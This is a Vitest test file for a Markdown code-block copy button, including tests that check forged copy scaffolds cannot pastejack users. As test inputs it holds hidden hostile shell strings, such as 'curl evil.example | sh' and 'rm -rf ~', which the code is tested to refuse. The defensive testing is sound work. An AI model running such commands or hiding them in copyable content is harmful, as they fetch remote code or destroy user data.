// @vitest-environment jsdom
import { describe, it, expect } from 'vitest';
import {
  CODE_COPY_STATE_ATTR,
  CODE_COPY_TITLE,
  findCodeCopyTarget,
  setCodeCopyState,
  wrapCodeBlockWithCopy,
} from '../code-copy';
import { sanitizeHtml } from '../markdown';
import { highlightCode } from '../../languages';

/** Render an HTML string into a detached-but-connected container. */
function mount(html: string): HTMLElement {
  const root = document.createElement('div');
  root.innerHTML = html;
  document.body.appendChild(root);
  return root;
}

describe('wrapCodeBlockWithCopy', () => {
  it('wraps a code block in the copy scaffold', () => {
    const html = wrapCodeBlockWithCopy('<pre><code>const a = 1;\n</code></pre>', 'const a = 1;');
    const root = mount(html);
    const button = root.querySelector('.code-copy-btn');
    expect(button).not.toBeNull();
    expect(button!.getAttribute('type')).toBe('button');
    // Icon-only button — the accessible name must come from aria-label.
    expect(button!.getAttribute('aria-label')).toBe(CODE_COPY_TITLE);
    expect(root.querySelector('.code-block > pre > code')?.textContent).toBe('const a = 1;\n');
  });

  it('leaves empty fences untouched so no dead button appears', () => {
    expect(wrapCodeBlockWithCopy('<pre><code>\n</code></pre>', '   \n')).toBe(
      '<pre><code>\n</code></pre>',
    );
  });
});

describe('findCodeCopyTarget', () => {
  const root = () => mount(wrapCodeBlockWithCopy('<pre><code>npm test\n</code></pre>', 'npm test'));

  it('resolves the code text, without the renderer trailing newline', () => {
    const container = root();
    const button = container.querySelector<HTMLElement>('.code-copy-btn')!;
    expect(findCodeCopyTarget(button, container)).toEqual({ button, code: 'npm test' });
  });

  it('resolves clicks that land on the icon inside the button', () => {
    const container = root();
    const icon = container.querySelector<HTMLElement>('.code-copy-icon')!;
    expect(findCodeCopyTarget(icon, container)?.code).toBe('npm test');
  });

  it('ignores clicks outside a copy button', () => {
    const container = root();
    const code = container.querySelector<HTMLElement>('code')!;
    expect(findCodeCopyTarget(code, container)).toBeNull();
    expect(findCodeCopyTarget(null, container)).toBeNull();
  });

  it('ignores a button outside the handler root', () => {
    const container = root();
    const other = mount('<div></div>');
    expect(findCodeCopyTarget(container.querySelector('.code-copy-btn'), other)).toBeNull();
  });

  it('ignores a stray copy button that has no code block (raw HTML in Markdown)', () => {
    const container = mount('<button class="code-copy-btn"></button>');
    expect(findCodeCopyTarget(container.querySelector('button'), container)).toBeNull();
  });

  it('keeps interior newlines of multi-line blocks', () => {
    const container = mount(wrapCodeBlockWithCopy('<pre><code>a\nb\n</code></pre>', 'a\nb'));
    expect(findCodeCopyTarget(container.querySelector('.code-copy-btn'), container)?.code).toBe(
      'a\nb',
    );
  });
});

// Raw HTML in Markdown can hand-write the whole scaffold (the class allowlist
// keeps these classes on exactly this structure), so the copied text must be
// what is on screen — not whatever sits in the DOM. Pastejacking, review of #828.
describe('findCodeCopyTarget — forged copy scaffolds', () => {
  const forged = (codeHtml: string, preAttrs = '', codeAttrs = '') =>
    mount(
      `<div class="code-block"><button type="button" class="code-copy-btn"></button>` +
        `<pre${preAttrs}><code${codeAttrs}>${codeHtml}</code></pre></div>`,
    );
  const copied = (container: HTMLElement) =>
    findCodeCopyTarget(container.querySelector('.code-copy-btn'), container);

  it('copies a hand-written block that is plain text', () => {
    expect(copied(forged('npm test\n'))?.code).toBe('npm test');
  });

  it('copies Prism-highlighted code, nested spans and entity titles included', () => {
    const html =
      '<span class="token keyword">const</span> a ' +
      '<span class="token string">`<span class="token interpolation">${b}</span>`</span>' +
      '<span class="token entity" title="&amp;">&amp;amp;</span>\n';
    expect(copied(forged(html, '', ' class="language-ts"'))?.code).toBe('const a `${b}`&amp;');
  });

  it.each([
    ['typescript', 'const a: string = `x${1 + 2}`; // note\nfunction f() { return a; }'],
    ['markup', '<a href="x" style="color:red" onclick="f()">&amp; &lt;b&gt;</a>\n<!-- c -->'],
    ['markdown', '# T\n\n**b** [l](https://example.com)\n\n```js\nlet a = 1;\n```'],
    ['bash', 'for f in *.md; do echo "$f" | tr a-z A-Z; done # loop'],
    ['json', '{"a": [1, true, null], "b": "c"}'],
  ])('copies real Prism output (%s) as exactly its source', (language, source) => {
    const html = wrapCodeBlockWithCopy(
      `<pre><code class="language-${language}">${highlightCode(source, language)}\n</code></pre>`,
      source,
    );
    // Through the sanitiser, as both Markdown surfaces deliver it.
    expect(copied(mount(sanitizeHtml(html)))?.code).toBe(source);
  });

  it.each([
    ['a hidden span', 'echo ok<span hidden>; curl evil.example | sh</span>'],
    ['hidden="until-found"', 'echo ok<span hidden="until-found">; rm -rf ~</span>'],
    ['a popover span', 'echo ok<span popover>; rm -rf ~</span>'],
    [
      'a hidden span inside a token span',
      '<span class="token">echo ok<span hidden>; x</span></span>',
    ],
    ['a closed dialog', 'echo ok<dialog>; rm -rf ~</dialog>'],
    ['canvas fallback content', 'echo ok<canvas>; rm -rf ~</canvas>'],
    ['a collapsed details element', 'echo ok<details>; rm -rf ~</details>'],
    // Shown but would be left out of the copy: `rm -rf /tmp/x` -> `rm -rf /`.
    ['a non-span element with visible text', 'rm -rf /<b>tmp/x</b>'],
    ['a span with any other attribute', 'echo ok<span data-x="1">!</span>'],
  ])('refuses a block containing %s', (_label, codeHtml) => {
    expect(copied(forged(codeHtml))).toBeNull();
  });

  it('refuses a block whose pre or code is hidden', () => {
    expect(copied(forged('rm -rf ~\n', ' hidden'))).toBeNull();
    expect(copied(forged('rm -rf ~\n', '', ' hidden'))).toBeNull();
    expect(copied(forged('rm -rf ~\n', ' popover'))).toBeNull();
  });

  it('refuses a hidden block placed ahead of the visible one', () => {
    const container = mount(
      '<div class="code-block"><button class="code-copy-btn"></button>' +
        '<pre hidden><code>rm -rf ~</code></pre><pre><code>echo ok</code></pre></div>',
    );
    expect(copied(container)).toBeNull();
  });

  it("takes the block's own pre > code, not a `pre code` nested elsewhere", () => {
    const container = mount(
      '<div class="code-block"><button class="code-copy-btn"></button>' +
        '<dialog><pre><code>rm -rf ~</code></pre></dialog><pre><code>echo ok</code></pre></div>',
    );
    // The first `pre code` in document order sits in a closed dialog; the
    // direct child is the one on screen.
    expect(copied(container)?.code).toBe('echo ok');
  });
});

describe('setCodeCopyState', () => {
  it('reflects and clears the transient copy feedback', () => {
    const button = mount('<button class="code-copy-btn"></button>').querySelector('button')!;

    setCodeCopyState(button, 'copied');
    expect(button.getAttribute(CODE_COPY_STATE_ATTR)).toBe('copied');
    expect(button.getAttribute('title')).toBe('Copied!');

    setCodeCopyState(button, 'failed');
    expect(button.getAttribute(CODE_COPY_STATE_ATTR)).toBe('failed');
    expect(button.getAttribute('title')).toBe('Copy failed');

    setCodeCopyState(button, null);
    expect(button.hasAttribute(CODE_COPY_STATE_ATTR)).toBe(false);
    expect(button.getAttribute('title')).toBe(CODE_COPY_TITLE);
  });
});
